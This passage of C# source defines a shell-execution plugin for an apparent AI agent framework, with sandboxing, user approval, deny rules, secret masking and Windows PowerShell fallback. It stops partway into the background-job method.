using System.ComponentModel;
using System.Text.RegularExpressions;
using Microsoft.Extensions.AI;
using Microsoft.Extensions.FileSystemGlobbing;
using fuseraft.Core;
using fuseraft.Core.Interfaces;
using fuseraft.Core.Models;
using fuseraft.Infrastructure.Agents;

namespace fuseraft.Infrastructure.Plugins;

/// <summary>
/// Gives agents the ability to execute shell commands and scripts.
///
/// SECURITY NOTE: This plugin runs arbitrary commands. In production, restrict agents
/// to a sandbox directory and consider using a container runtime or a restricted shell.
///
/// When <paramref name="sandboxRoot"/> is provided, every command's working directory is
/// constrained to that root. Commands that omit a <c>workingDirectory</c> argument default
/// to the sandbox root rather than the process current directory.
/// </summary>
public sealed class ShellPlugin : IDisposable
{
    private static readonly string Shell     = ShellEnvironment.Shell;
    private static readonly string ShellFlag = ShellEnvironment.ShellFlag;

    // Agents very commonly default to PowerShell syntax on Windows (Get-ChildItem, $env:,
    // Where-Object, ...) even though cmd.exe is the sandboxed default shell here. cmd.exe has
    // no notion of cmdlets, so it fails to resolve the leading token and always reports this
    // exact, well-known message. Detecting it lets us retry once via PowerShell instead of
    // handing the agent a failure it would just retry itself — saving a wasted tool call.
    private const string CmdUnrecognizedCommandMessage = "is not recognized as an internal or external command";

    private static bool IsCmdUnrecognizedCommand(string text) =>
        text.Contains(CmdUnrecognizedCommandMessage, StringComparison.OrdinalIgnoreCase);

    internal static bool LooksLikeShellMismatch(ProcessResult result) =>
        !result.Succeeded &&
        (IsCmdUnrecognizedCommand(result.Stdout) || IsCmdUnrecognizedCommand(result.Stderr));

    // Windows-only: if cmd.exe couldn't resolve the command at all, retry it via PowerShell
    // before returning to the caller. Only the successful PowerShell result replaces the
    // original — if PowerShell also fails, the original cmd.exe failure is preserved since
    // it's no less informative and avoids conflating two unrelated error messages.
    private static async Task<ProcessResult> WithWindowsPowerShellFallbackAsync(
        ProcessResult primary, Func<Task<ProcessResult>> retryViaPowerShell)
    {
        if (!OperatingSystem.IsWindows() || !LooksLikeShellMismatch(primary))
            return primary;

        var retried = await retryViaPowerShell();
        return retried.Succeeded ? retried : primary;
    }

    private const string TimeoutParamDescription =
        "Seconds before the command is killed; 0 = default. Never run a server or other long-running " +
        "process here: use shell_run_background if available, else ask the user to start it.";

    // A model that passes 0 usually means "don't wait" or "no limit". Neither is safe here: no
    // limit lets a server (dotnet run, npm start) block the turn forever, so take the default.
    internal static int EffectiveTimeout(int requested, int fallback) => requested > 0 ? requested : fallback;

    private const string ShellParamDescription =
        "Windows only. 'powershell' runs it verbatim in PowerShell (use for nested quotes, e.g. JSON); " +
        "'cmd' forces cmd.exe. Omitted: cmd.exe, or PowerShell if the command plainly is.";

    // Parses the shell argument, and refuses one this platform can't honor.
    private static string? ResolveShellArg(string? shell, out WindowsShell? choice)
    {
        if (WindowsShellRouting.ParseShellArg(shell, out choice) is { } error)
            return PluginResult.Error(error);
        if (choice is not null && !OperatingSystem.IsWindows())
            return PluginResult.Error($"shell='{shell}' is only available on Windows; commands here run in {Shell}. Leave shell out.");
        return null;
    }

    // The PowerShell script to run for `command` on Windows, or null to run it in cmd.exe. Named
    // PowerShell runs the command as written — unwrapping a `powershell -Command "..."` the model
    // wrote anyway. Unnamed, explicit invocations and plain PowerShell syntax are routed up front
    // (see WindowsShellRouting.TryRouteToPowerShell); everything else goes to cmd.exe.
    private static string? PowerShellScriptFor(string command, WindowsShell? choice) => choice switch
    {
        WindowsShell.PowerShell => WindowsShellRouting.TryExtractPowerShellScript(command, out var inner) ? inner : command,
        WindowsShell.Cmd        => null,
        _                       => WindowsShellRouting.TryRouteToPowerShell(command, out var routed) ? routed : null,
    };

    // Runs `script` in PowerShell with no command-line parsing in between: as -EncodedCommand, or
    // from a temp .ps1 file when it's too long for a command line.
    private static async Task<ProcessResult> RunPowerShellAsync(string script, string? workingDirectory, int timeoutSeconds, CancellationToken cancellationToken = default) =>
        WindowsShellRouting.EncodedCommandArgs(script) is { } args
            ? await ProcessHelper.RunAsync(ProcessHelper.WindowsPowerShellPath.Value, args, workingDirectory, timeoutSeconds, cancellationToken: cancellationToken)
            : await RunPowerShellFileAsync(script, workingDirectory, timeoutSeconds, cancellationToken);

    private static async Task<ProcessResult> RunPowerShellFileAsync(string script, string? workingDirectory, int timeoutSeconds, CancellationToken cancellationToken = default)
    {
        // .ps1, not the .cmd a script would otherwise get: PowerShell applies script-file policy
        // (execution policy, etc.) by extension.
        var psFile = FuseraftPaths.NewTempFile("script", ".ps1");
        try
        {
            var (text, encoding) = WindowsShellRouting.ScriptFile(script);
            await File.WriteAllTextAsync(psFile, text, encoding);
            return await ProcessHelper.RunAsync(
                ProcessHelper.WindowsPowerShellPath.Value, WindowsShellRouting.FileArgs(psFile),
                workingDirectory, timeoutSeconds, cancellationToken: cancellationToken);
        }
        finally
        {
            try { File.Delete(psFile); } catch { /* best effort */ }
        }
    }

    private readonly string? _sandboxRoot;
    private readonly IncludedRootsState _includedRoots;
    private readonly Func<string, Task<bool>>? _approveCommand;
    private readonly ShellPolicy? _shellPolicy;
    private readonly bool _blockCredentialFiles;
    private readonly Matcher? _denyMatcher;
    private readonly IEventSink? _eventSink;
    private readonly ContainerShell? _container;
    private readonly OsSandbox? _osSandbox;
    private readonly bool _ownsContainer;
    // set_env's variables when commands run in the container: they go to each command, not to this process.
    private readonly System.Collections.Concurrent.ConcurrentDictionary<string, string> _containerEnv = new(StringComparer.Ordinal);

    // Variables set with set_env reach commands whatever the policy says: the model chose their values itself.
    private readonly System.Collections.Concurrent.ConcurrentDictionary<string, byte> _setNames = new(StringComparer.OrdinalIgnoreCase);
    private readonly ShellEnvironmentPolicy? _environmentPolicy;

    // set_env's variables for this machine's commands, null for one it cleared. Kept here, not in this process's
    // environment: a `serve` daemon runs task after task, and every process it started later inherited them.
    private readonly System.Collections.Concurrent.ConcurrentDictionary<string, string?> _hostEnv =
        new(OperatingSystem.IsWindows() ? StringComparer.OrdinalIgnoreCase : StringComparer.Ordinal);

    // A container's commands get only the variables set with set_env, so the policy applies to this machine's commands.
    private IDisposable ShapedEnvironment()
    {
        var policy = _environmentPolicy is { InheritsEverything: false } p ? p : null;
        if (policy is null && _hostEnv.IsEmpty) return ProcessHelper.ShapeEnvironment(null);
        return ProcessHelper.ShapeEnvironment(env =>
        {
            policy?.Apply(env, [.. _setNames.Keys]);
            foreach (var (name, value) in _hostEnv)
                if (value is null) env.Remove(name); else env[name] = value;
        });
    }
    private readonly object _tempDirLock = new();
    private string? _sessionTempDir;

    // Background job registry
    private readonly System.Collections.Concurrent.ConcurrentDictionary<string, BackgroundJob> _jobs = new();

    private sealed class BackgroundJob(string jobId, string? workingDirectory = null)
    {
        public string JobId { get; } = jobId;
        public string? WorkingDirectory { get; } = workingDirectory;
        public System.Diagnostics.Process? Process { get; set; }
        public readonly System.Text.StringBuilder Output = new();
        public readonly object OutputLock = new();
        public Task? ReaderTask { get; set; }
        public bool Killed { get; set; }

        public bool IsRunning  => Process is not null && !Process.HasExited && !Killed;
        public int? ExitCode   => Process?.HasExited == true ? Process.ExitCode : null;

        private const int MaxOutputBytes = 100_000;

        public void AppendOutput(string chunk)
        {
            lock (OutputLock)
            {
                if (Output.Length + chunk.Length > MaxOutputBytes)
                {
                    var keep = MaxOutputBytes / 2;
                    Output.Remove(0, Output.Length - keep);
                    Output.Insert(0, "[… earlier output trimmed …]\n");
                }
                Output.Append(chunk);
            }
        }

        public string ReadOutput()
        {
            lock (OutputLock) return Output.ToString();
        }

        public void ClearOutput()
        {
            lock (OutputLock) Output.Clear();
        }

        // Process.HasExited and "the stdout/stderr pipes have been fully drained into Output"
        // are two independently-timed signals — the OS process can exit before ReaderTask's
        // async ReadLineAsync loops finish pumping the last buffered lines. Callers that are
        // about to report a job as finished (status or output) must await this first, or they
        // can observe a [COMPLETED]/[FAILED] job with output that hasn't arrived yet. Bounded
        // by timeout so a reader that never reaches EOF (e.g. a child left holding the pipe
        // open) can't block status reporting indefinitely.
        public async Task EnsureDrainedAsync(TimeSpan timeout)
        {
            if (Process?.HasExited != true) return;
            var reader = ReaderTask;
            if (reader is null || reader.IsCompleted) return;
            try { await reader.WaitAsync(timeout); } catch { /* timed out or faulted — report with whatever's captured so far */ }
        }
    }

    private static System.Diagnostics.ProcessStartInfo BuildBackgroundStartInfo(string exe, string workingDirectory)
    {
        var startInfo = new System.Diagnostics.ProcessStartInfo
        {
            FileName               = exe,
            WorkingDirectory       = workingDirectory,
            RedirectStandardInput  = true,
            RedirectStandardOutput = true,
            RedirectStandardError  = true,
            UseShellExecute        = false,
            CreateNoWindow         = true,
        };
        ProcessHelper.ApplyEnvironmentShape(startInfo);
        ProcessHelper.PreferUtf8(startInfo);
        return startInfo;
    }

    private static System.Diagnostics.Process LaunchBackgroundProcess(System.Diagnostics.ProcessStartInfo startInfo)
    {
        ProcessHelper.DetachFromTerminal(startInfo);
        GitHubCliCredentials.Apply(startInfo);
        var process = new System.Diagnostics.Process { StartInfo = startInfo };
        process.Start();
        process.StandardInput.Close();
        return process;
    }

    // Starts a redirected child process with each element passed as a separate argument
    // (bypasses shell quoting). Use for direct executables like powershell.exe. Throws on
    // failure — caller decides how to report it.
    private System.Diagnostics.Process StartHost(string exe, IEnumerable<string> args, string workingDirectory)
    {
        var (program, hostArgs) = Host(exe, args, workingDirectory);
        return StartProcess(program, hostArgs, workingDirectory);
    }

    private static System.Diagnostics.Process StartProcess(string exe, IEnumerable<string> args, string workingDirectory)
    {
        var startInfo = BuildBackgroundStartInfo(exe, workingDirectory);
        foreach (var arg in args) startInfo.ArgumentList.Add(arg);
        return LaunchBackgroundProcess(startInfo);
    }

    // Starts a redirected child process with a raw argument string. Use when exe is itself a
    // shell (cmd.exe) that must re-parse the string as its own command line — ArgumentList's
    // re-quoting doesn't match cmd.exe's quoting rules and corrupts embedded quotes.
    private static System.Diagnostics.Process StartProcess(string exe, string arguments, string workingDirectory)
    {
        var startInfo = BuildBackgroundStartInfo(exe, workingDirectory);
        startInfo.Arguments = arguments;
        return LaunchBackgroundProcess(startInfo);
    }

    // Attaches a job to a started process and begins draining its stdout/stderr into the
    // job's output buffer. Reading only starts here, so callers that need to discard output
    // from a previous attempt (see the PowerShell retry below) can safely clear it first.
    private static void WireOutputReaders(BackgroundJob job, System.Diagnostics.Process process)
    {
        job.Process = process;
        job.ReaderTask = Task.WhenAll(
            Task.Run(async () =>
            {
                try
                {
                    string? line;
                    while ((line = await process.StandardOutput.ReadLineAsync()) is not null)
                        job.AppendOutput(line + "\n");
                }
                catch { /* process may have exited */ }
            }),
            Task.Run(async () =>
            {
                try
                {
                    string? line;
                    while ((line = await process.StandardError.ReadLineAsync()) is not null)
                        job.AppendOutput($"[stderr] {line}\n");
                }
                catch { /* process may have exited */ }
            }));
    }

    // Background commands that turn out to be PowerShell syntax fail near-instantly under
    // cmd.exe with the same "not recognized" signature as the synchronous shell_run path.
    // Give the process a brief grace window to hit that failure; if it does, swap in a
    // PowerShell process before the job ID is ever handed back, so the agent never sees the
    // failed cmd.exe attempt. A command that's still running (or exited cleanly, or failed for
    // an unrelated reason) after the window is left alone.
    private static readonly TimeSpan BackgroundMismatchGracePeriod = TimeSpan.FromMilliseconds(400);

    // Bound on how long GetJobStatus/GetJobOutput will wait for a just-exited job's output
    // readers to finish draining before reporting its final state. See BackgroundJob.EnsureDrainedAsync.
    private static readonly TimeSpan JobDrainTimeout = TimeSpan.FromSeconds(2);

    private static async Task RetryBackgroundJobViaPowerShellIfMismatchedAsync(
        BackgroundJob job, System.Diagnostics.Process originalProcess, string command, string workingDirectory)
    {
        await Task.WhenAny(originalProcess.WaitForExitAsync(), Task.Delay(BackgroundMismatchGracePeriod));

        if (!originalProcess.HasExited || originalProcess.ExitCode == 0)
            return;

        if (!IsCmdUnrecognizedCommand(job.ReadOutput()))
            return;

        if (WindowsShellRouting.EncodedCommandArgs(command) is not { } args)
            return;

        System.Diagnostics.Process retryProcess;
        try
        {
            retryProcess = StartProcess(ProcessHelper.WindowsPowerShellPath.Value, args, workingDirectory);
        }
        catch
        {
            return; // PowerShell unavailable — leave the original cmd.exe failure visible
        }

        job.ClearOutput();
        WireOutputReaders(job, retryProcess);
        try { originalProcess.Dispose(); } catch { /* already exited */ }
    }

    /// <param name="container">Runs every command in this container instead of on this machine.</param>
    /// <param name="ownsContainer">Whether disposing the plugin removes the container; false when the caller shares it.</param>
    public ShellPlugin(string? sandboxRoot = null, Func<string, Task<bool>>? approveCommand = null, ShellPolicy? shellPolicy = null, IEventSink? eventSink = null, IncludedRootsState? includedRoots = null, bool blockCredentialFiles = true, IReadOnlyList<string>? denyPatterns = null, ContainerShell? container = null, bool ownsContainer = true,
        ShellEnvironmentPolicy? environmentPolicy = null, OsSandbox? osSandbox = null)
    {
        _environmentPolicy = environmentPolicy;
        _container = container;
        _osSandbox = OperatingSystem.IsWindows() ? null : osSandbox;
        _ownsContainer = ownsContainer;
        if (container is not null) container.JobsRunning = () => _jobs.Values.Any(j => j.IsRunning);
        _blockCredentialFiles = blockCredentialFiles;
        _sandboxRoot    = sandboxRoot is not null ? FuseraftPaths.ExpandPath(sandboxRoot) : null;
        _denyMatcher    = FileSystemSandbox.BuildDenyMatcher(denyPatterns);
        KnownSecretFiles.Track(_sandboxRoot, denyPatterns, includeHomeCredentials: blockCredentialFiles);
        _includedRoots  = includedRoots ?? IncludedRootsState.Empty;
        _approveCommand = approveCommand;
        _shellPolicy    = shellPolicy;
        _eventSink      = eventSink;
    }

    // What the model is allowed to see of a command's output: a denied file's patch body hidden (so
    // `shell_run "git diff"` can't print a tracked .env that git_diff would refuse), then every known
    // secret value masked. `workingDirectory` is where the command ran.
    internal string ScrubOutput(string text, string? workingDirectory) =>
        EnvSecretMasker.Mask(ScrubPatches(text, workingDirectory));

    private string Present(ProcessResult result, string? workingDirectory) =>
        (result with
        {
            Stdout = ScrubPatches(result.Stdout, workingDirectory),
            Stderr = ScrubPatches(result.Stderr, workingDirectory),
        }).ToPluginOutput();

    // The session's set_env values, which this process's environment doesn't hold, are masked with it.
    private string ScrubPatches(string text, string? workingDirectory)
    {
        if (_denyMatcher is not null && GitDeniedContentFilter.ContainsPatch(text))
            text = GitDeniedContentFilter.HideDeniedSections(text, RepoTopLevel(workingDirectory), _denyMatcher, _sandboxRoot, out _);
        if (!_hostEnv.IsEmpty) text = EnvSecretMasker.MaskValuesOf(text, _hostEnv.Select(v => (v.Key, v.Value)));
        if (!_containerEnv.IsEmpty) text = EnvSecretMasker.MaskValuesOf(text, _containerEnv.Select(v => (v.Key, (string?)v.Value)));
        return text;
    }

    // Diff paths are relative to the repository top-level. Walking up to the nearest `.git` finds it
    // without spawning a process (and handles worktrees/submodules, where `.git` is a file).
    private string RepoTopLevel(string? workingDirectory)
    {
        var start = workingDirectory ?? _sandboxRoot ?? Directory.GetCurrentDirectory();
        for (var dir = new DirectoryInfo(start); dir is not null; dir = dir.Parent)
        {
            var git = Path.Combine(dir.FullName, ".git");
            if (Directory.Exists(git) || File.Exists(git)) return dir.FullName;
        }
        return start;
    }

    /// <summary>Ends what a session left here (background jobs, its temp folder, the variables it set), so the next session, in a `serve` daemon, starts clean.</summary>
    public void EndSession()
    {
        foreach (var (jobId, job) in _jobs)
        {
            if (job.IsRunning)
            {
                // Killing `podman exec` leaves the command running in the container.
                try { _container?.KillAsync(jobId).Wait(TimeSpan.FromSeconds(20)); } catch { }
                try { job.Process?.Kill(entireProcessTree: true); } catch { }
            }
            try { job.Process?.Dispose(); } catch { }
        }
        _jobs.Clear();

        lock (_tempDirLock)
        {
            if (_sessionTempDir is not null && Directory.Exists(_sessionTempDir))
                try { Directory.Delete(_sessionTempDir, recursive: true); } catch { /* best effort */ }
            _sessionTempDir = null;
        }
        // The container's temp folder is the session's too (GetSessionTempDir); the container itself is kept.
        if (_container is not null && Directory.Exists(_container.SharedTempDir))
            foreach (var entry in new DirectoryInfo(_container.SharedTempDir).EnumerateFileSystemInfos())
                try { if (entry is DirectoryInfo d) d.Delete(recursive: true); else entry.Delete(); } catch { /* best effort */ }

        _hostEnv.Clear();
        _containerEnv.Clear();
        _setNames.Clear();
    }

    public void Dispose()
    {
        if (_sessionTempDir is not null && Directory.Exists(_sessionTempDir))
            try { Directory.Delete(_sessionTempDir, recursive: true); } catch { /* best effort */ }

        foreach (var job in _jobs.Values)
        {
            try { job.Process?.Kill(entireProcessTree: true); } catch { }
            try { job.Process?.Dispose(); } catch { }
        }
        _jobs.Clear();
        // Removing the container ends whatever its commands left running.
        if (_ownsContainer) _container?.Dispose();
    }

    /// <summary>The container commands run in, or null when they run on this machine.</summary>
    public ContainerShell? Container => _container;

    /// <summary>The OS sandbox commands run in, or null.</summary>
    public OsSandbox? OsSandbox => _osSandbox;

    // A host command, wrapped in the OS sandbox when there is one.
    private (string Program, IEnumerable<string> Args) Host(string program, IEnumerable<string> args, string? workingDirectory) =>
        _osSandbox is null ? (program, args) : _osSandbox.Wrap(program, args, workingDirectory ?? _sandboxRoot ?? Directory.GetCurrentDirectory());

    /// <summary>
    /// Runs <paramref name="program"/> where this plugin runs commands: in its container, or here. For sibling plugins
    /// (<c>Probe</c>) that start processes on its behalf, after <see cref="VetAsync"/>.
    /// </summary>
    internal async Task<ProcessResult> RunProgramAsync(string program, IReadOnlyList<string> args, string? workingDirectory, int timeoutSeconds, CancellationToken cancellationToken = default)
    {
        if (_container is not null)
            return await _container.RunProgramAsync(program, args, workingDirectory, timeoutSeconds, _containerEnv, cancellationToken);
        using var shaped = ShapedEnvironment();
        var (hostProgram, hostArgs) = Host(program, args, workingDirectory);
        return await ProcessHelper.RunAsync(hostProgram, hostArgs, workingDirectory, timeoutSeconds, cancellationToken: cancellationToken);
    }

    /// <summary>A new temp file path that the commands can read too: in the container's shared folder when there is one.</summary>
    internal string NewSharedTempFile(string prefix, string extension) =>
        _container is not null
            ? Path.Combine(_container.SharedTempDir, $"{prefix}_{Guid.NewGuid():N}{extension}")
            : FuseraftPaths.NewTempFile(prefix, extension);

    // Core execution

    // Set while a command the team file itself names runs, such as a check step's: a person already chose it, so it isn't
    // asked about again. The deny rules still apply.
    private static readonly AsyncLocal<bool> PreApproved = new();

    /// <summary>Runs a command the team file names (a check step's), under the same policy as any command but without asking a person.</summary>
    internal async Task<string> RunPreApprovedAsync(string command, int timeoutSeconds, CancellationToken cancellationToken)
    {
        PreApproved.Value = true;
        try { return await RunAsync(command, timeoutSeconds: timeoutSeconds, cancellationToken: cancellationToken); }
        finally { PreApproved.Value = false; }
    }

    [Description("Run a shell command and return stdout/stderr.")]
    public async Task<string> RunAsync(
        [Description("Shell command to execute.")] string command,
        [Description("Working directory.")] string? workingDirectory = null,
        [Description(TimeoutParamDescription)] int timeoutSeconds = 60,
        [Description("Return just 'OK' on success; failures always return full output.")] bool quiet = false,
        [Description(ShellParamDescription)] string? shell = null,
        CancellationToken cancellationToken = default)
    {
        using var shaped = ShapedEnvironment();
        timeoutSeconds = EffectiveTimeout(timeoutSeconds, 60);

        // LLM outputs sometimes carry HTML entity encoding (e.g. &amp;&amp; instead of &&).
        // Decode before passing to the shell so commands execute as intended — outside quoted
        // strings only, where a filename may genuinely contain "&gt;".
        command = HtmlEntityArtifacts.DecodeOutsideQuotes(command);

        var shellDenial = ResolveShellArg(shell, out var shellChoice);
        if (shellDenial is not null) return shellDenial;

        var placeholderDenial = CheckForElisionPlaceholder(command);
        if (placeholderDenial is not null) return placeholderDenial;

        var sudoDenial = CheckForSudo(command);
        if (sudoDenial is not null) return sudoDenial;

        var dangerDenial = CheckForDangerousCommand(command);
        if (dangerDenial is not null) return dangerDenial;

        var policyDenial = CheckShellPolicy(command);
        if (policyDenial is not null) return policyDenial;

        if (_approveCommand is not null && !PreApproved.Value && !await _approveCommand(command))
            return PluginResult.Denied("Shell command blocked by user.");

        var denial = ValidateWorkingDirectory(workingDirectory, out var resolvedDir);
        if (denial is not null) return denial;

        ProcessResult result;
        if (_container is not null)
        {
            result = await _container.RunCommandAsync(command, resolvedDir, timeoutSeconds, _containerEnv, cancellationToken);
        }
        else if (OperatingSystem.IsWindows() && PowerShellScriptFor(command, shellChoice) is { } script)
        {
            result = await RunPowerShellAsync(script, resolvedDir, timeoutSeconds, cancellationToken);
        }
        else if (OperatingSystem.IsWindows())
        {
            // Use the raw-string overload, not ArgumentList: cmd.exe's own /c parser doesn't
            // follow the same quoting convention .NET uses to encode ArgumentList elements, so
            // re-quoting the command here corrupts any embedded quotes (e.g. git commit -m "...")
            // before cmd.exe ever sees them.
            result = await ProcessHelper.RunAsync(
                Shell, $"{ShellFlag} {command}",
                resolvedDir, timeoutSeconds, cancellationToken: cancellationToken);

            // Last resort for PowerShell the routing didn't recognize — not when cmd was asked for.
            if (shellChoice is null)
                result = await WithWindowsPowerShellFallbackAsync(result, () =>
                    RunPowerShellAsync(command, resolvedDir, timeoutSeconds, cancellationToken));
        }
        else
        {
            // Unix shells take the whole command as a single argv element (bash -c "<command>").
            // ArgumentList encodes that correctly; unlike cmd.exe there's no raw-string
            // re-parse hazard here, so there's no reason to bypass .NET's own quoting.
            var (hostProgram, hostArgs) = Host(Shell, [ShellFlag, command], resolvedDir);
            result = await ProcessHelper.RunAsync(
                hostProgram, hostArgs,
                resolvedDir, timeoutSeconds, cancellationToken: cancellationToken);
        }

        var output = Present(result, resolvedDir);

        if (_eventSink is not null && IsBuildCommand(command))
        {
            var rawOutput  = result.Stdout + "\n" + result.Stderr;
            var commitHash = result.Succeeded ? await TryCaptureCommitHashAsync(resolvedDir) : null;
            _eventSink.Emit(new BuildResultEvent(
                Succeeded:  result.Succeeded,
                ExitCode:   result.ExitCode,
                Command:    command,
                CommitHash: commitHash,
                Errors:     ParseCompilerErrors(rawOutput))
            { Timestamp = DateTimeOffset.UtcNow });
        }

        return quiet && result.Succeeded ? "OK" : output;
    }

    private static async Task<string?> TryCaptureCommitHashAsync(string? workingDir)
    {
        try
        {
            var r = await ProcessHelper.RunAsync("git", ["rev-parse", "HEAD"], workingDir, 5);
            return r.Succeeded ? r.Stdout.Trim() : null;
        }
        catch { return null; }
    }

    private static readonly string[] BuildCommandPrefixes =
    [
        "dotnet build", "dotnet publish", "dotnet test",
        "cargo build",  "cargo test",     "cargo check",
        "go build",     "go test",        "go vet",
        "npm run build", "npm run test",  "npm test",
        "yarn build",   "yarn test",
        "python -m pytest", "pytest",
        "gradle build", "gradle test",
        "mvn package",  "mvn test",       "mvn compile",
        "cmake --build", "tsc",           "ng build",
    ];

    private static bool IsBuildCommand(string command)
    {
        var trimmed = command.Trim();
        foreach (var prefix in BuildCommandPrefixes)
        {
            if (trimmed.StartsWith(prefix, StringComparison.OrdinalIgnoreCase))
                return true;
        }
        // bare "make" with or without args
        if (trimmed.Equals("make", StringComparison.OrdinalIgnoreCase) ||
            trimmed.StartsWith("make ", StringComparison.OrdinalIgnoreCase))
            return true;
        return false;
    }

    private static readonly Regex GoErrorLine =
        new(@"^\./[^:]+:\d+:\d+: (?!warning:)", RegexOptions.Compiled);

    private static List<string> ParseCompilerErrors(string output)
    {
        const int MaxErrors = 20;
        var errors = new List<string>();
        foreach (var line in output.Split('\n'))
        {
            var trimmed = line.Trim();
            if (string.IsNullOrEmpty(trimmed)) continue;

            bool isDotNet  = trimmed.Contains("): error CS", StringComparison.OrdinalIgnoreCase)
                          || trimmed.Contains("): error FS", StringComparison.OrdinalIgnoreCase);
            bool isRust    = trimmed.StartsWith("error[", StringComparison.Ordinal);
            bool isGo      = GoErrorLine.IsMatch(trimmed);
            bool isGeneric = trimmed.StartsWith("error:", StringComparison.OrdinalIgnoreCase)
                          || trimmed.Contains(": error:", StringComparison.OrdinalIgnoreCase);

            if (isDotNet || isRust || isGo || isGeneric)
            {
                errors.Add(trimmed);
                if (errors.Count >= MaxErrors) break;
            }
        }
        return errors;
    }

    [Description("Write a script to a temp file and execute it. On Windows it runs as a .ps1 with shell='powershell' or when it's plainly PowerShell, otherwise as a .cmd batch file.")]
    public async Task<string> RunScriptAsync(
        [Description("Script body.")] string script,
        [Description("Working directory.")] string? workingDirectory = null,
        [Description(TimeoutParamDescription)] int timeoutSeconds = 120,
        [Description(ShellParamDescription)] string? shell = null,
        CancellationToken cancellationToken = default)
    {
        using var shaped = ShapedEnvironment();
        timeoutSeconds = EffectiveTimeout(timeoutSeconds, 120);

        var shellDenial = ResolveShellArg(shell, out var shellChoice);
        if (shellDenial is not null) return shellDenial;

        var placeholderDenial = CheckForElisionPlaceholder(script);
        if (placeholderDenial is not null) return placeholderDenial;

        var sudoDenial = CheckForSudo(script);
        if (sudoDenial is not null) return sudoDenial;

        var dangerDenial = CheckForDangerousCommand(script);
        if (dangerDenial is not null) return dangerDenial;

        var policyDenial = CheckShellPolicy(script);
        if (policyDenial is not null) return policyDenial;

        if (_approveCommand is not null && !await _approveCommand(script))
            return PluginResult.Denied("Shell script blocked by user.");

        var denial = ValidateWorkingDirectory(workingDirectory, out var resolvedDir);
        if (denial is not null) return denial;

        if (_container is not null)
        {
            var shared = NewSharedTempFile("script", ".sh");
            try
            {
                await File.WriteAllTextAsync(shared, script, cancellationToken);
                return Present(await _container.RunScriptFileAsync(shared, resolvedDir, timeoutSeconds, _containerEnv, cancellationToken), resolvedDir);
            }
            finally
            {
                try { File.Delete(shared); } catch { /* best effort */ }
            }
        }

        if (OperatingSystem.IsWindows() &&
            (shellChoice == WindowsShell.PowerShell ||
             (shellChoice is null && WindowsShellRouting.LooksLikePowerShellScript(script))))
            return Present(await RunPowerShellFileAsync(script, resolvedDir, timeoutSeconds, cancellationToken), resolvedDir);

        var ext     = OperatingSystem.IsWindows() ? ".cmd" : ".sh";
        var tmpFile = FuseraftPaths.NewTempFile("script", ext);

        try
        {
            await File.WriteAllTextAsync(tmpFile, script);

            if (!OperatingSystem.IsWindows())
            {
                // Make the script executable on Unix.
                var chmod = await ProcessHelper.RunAsync("chmod", $"+x \"{tmpFile}\"");
                if (!chmod.Succeeded)
                    return PluginResult.Error($"Failed to make script executable: {chmod.Stderr.Trim()}");
            }

            var (scriptProgram, scriptArgs) = Host(Shell, [ShellFlag, tmpFile], resolvedDir);
            var result = await ProcessHelper.RunAsync(scriptProgram, scriptArgs, resolvedDir, timeoutSeconds, cancellationToken: cancellationToken);

            if (shellChoice is null)
                result = await WithWindowsPowerShellFallbackAsync(result, () =>
                    RunPowerShellFileAsync(script, resolvedDir, timeoutSeconds, cancellationToken));

            return Present(result, resolvedDir);
        }
        finally
        {
            try { File.Delete(tmpFile); } catch { /* best effort */ }
        }
    }

    // Environment helpers

    [Description("Get an environment variable value. Values of secret-looking variables (KEY/TOKEN/SECRET/PASSWORD names) are hidden — reference them as $NAME in commands instead.")]
    public string GetEnv([Description("Variable name.")] string name)
    {
        if (_container is not null && !_containerEnv.ContainsKey(name))
            return PluginResult.Info($"{name} isn't set with set_env. Commands run in a container, so this machine's variables don't apply; run `printenv {name}` to see the container's.");
        if (_container is null && _environmentPolicy is { } policy && !policy.Allows(name) && !_setNames.ContainsKey(name))
            return PluginResult.Info($"Commands don't see {name}: the user's shell settings leave it out of their environment.");
        var value = (_container is not null ? _containerEnv[name]
            : _hostEnv.TryGetValue(name, out var set) ? set : Environment.GetEnvironmentVariable(name)) ?? string.Empty;
        return value.Length > 0 && EnvSecretMasker.IsSensitiveName(name)
            ? EnvSecretMasker.Placeholder
            : EnvSecretMasker.Mask(value);
    }

    [Description("Set an environment variable for this session.")]
    public string SetEnv(
        [Description("Variable name.")] string name,
        [Description("Value. Pass empty string to clear.")] string value)
    {
        if (string.IsNullOrWhiteSpace(name))
            return PluginResult.Error("Variable name must not be empty.");

        if (_container is not null)
        {
            if (!System.Text.RegularExpressions.Regex.IsMatch(name, "^[A-Za-z_][A-Za-z0-9_]*$"))
                return PluginResult.Error($"'{name}' isn't a valid variable name: letters, digits and _, not starting with a digit.");
            if (string.IsNullOrEmpty(value))
            {
                _containerEnv.TryRemove(name, out _);
                return PluginResult.Ok($"Cleared environment variable '{name}'.");
            }
            _containerEnv[name] = value;
            return PluginResult.Ok($"Set {name}={value} for the commands this session runs.");
        }

        if (string.IsNullOrEmpty(value))
        {
            _setNames.TryRemove(name, out _);
            _hostEnv[name] = null;
            return PluginResult.Ok($"Cleared environment variable '{name}'.");
        }

        _hostEnv[name] = value;
        _setNames[name] = 0;
        return PluginResult.Ok($"Set {name}={value}");
    }

    [Description("Get the path of a program (like 'which').")]
    public async Task<string> WhichAsync([Description("Program name.")] string program)
    {
        if (_container is not null)
        {
            var found = await _container.RunProgramAsync("sh", ["-c", "command -v -- \"$1\"", "sh", program], null, 30, _containerEnv, CancellationToken.None);
            return found.ExitCode == 0 && found.Stdout.Trim().Length > 0
                ? found.Stdout.Trim()
                : PluginResult.NotFound($"'{program}' is not in the container's PATH.");
        }

        var cmd = OperatingSystem.IsWindows() ? "where" : "which";
        using var shaped = ShapedEnvironment();
        var result = await ProcessHelper.RunAsync(cmd, program);
        return result.Succeeded
            ? result.Stdout.Trim()
            : PluginResult.NotFound($"'{program}' is not in PATH.");
    }

    [Description("Get the effective default working directory.")]
    public string GetWorkingDirectory() => _sandboxRoot ?? Directory.GetCurrentDirectory();

    [Description("Get a session-scoped temp directory (auto-deleted on exit).")]
    public string GetSessionTempDir()
    {
        if (_container is not null) return _container.SharedTempDir;
        if (_sessionTempDir is null)
        {
            lock (_tempDirLock)
            {
                if (_sessionTempDir is null)
                {
                    _sessionTempDir = FuseraftPaths.NewTempDir();
                }
            }
        }
        return _sessionTempDir;
    }

    // Background jobs

    [Description("Run a shell command in the background. Returns a job ID.")]
    public async Task<string> RunBackgroundAsync(
        [Description("Shell command.")] string command,
        [Description("Working directory.")] string? workingDirectory = null,
        [Description(ShellParamDescription)] string? shell = null)
    {
